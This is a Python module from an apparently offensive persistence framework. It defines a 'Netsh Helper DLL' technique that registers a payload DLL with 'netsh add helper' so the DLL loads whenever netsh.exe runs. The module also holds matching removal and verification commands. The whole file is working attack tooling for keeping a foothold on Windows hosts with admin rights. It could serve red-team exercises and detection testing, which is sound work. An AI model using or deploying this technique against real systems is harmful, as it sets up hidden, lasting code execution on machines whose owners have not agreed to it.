"""Windows Netsh helper DLL persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines
from ...core.models import Param, ShellStep, Step


class NetshHelperTechnique(SairentoTechnique):
    id = "win-netsh"
    name = "Netsh Helper DLL"
    platform = "windows"
    privilege = "admin"
    difficulty = 3
    summary = "Registers a DLL as a netsh helper so it loads whenever netsh.exe runs."
    params = [
        name_param(),
        Param(
            "payload",
            "Payload DLL path",
            default=r"C:\Tools\payload.dll",
            help="Full path to the DLL registered with 'netsh add helper'",
            required=True,
            identity=True,
        ),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        return no_quotes_newlines(params, ["payload"])

    def install_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"]
        return [ShellStep(f'netsh add helper "{payload}"', "Register netsh helper DLL")]

    def remove_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"]
        return [
            ShellStep(
                f'netsh delete helper "{payload}" >nul 2>&1',
                "Delete netsh helper DLL",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"]
        return [
            ShellStep(
                f'netsh show helper 2>nul | findstr /i /c:"{payload}" >nul',
                "Check netsh helper list",
            )
        ]
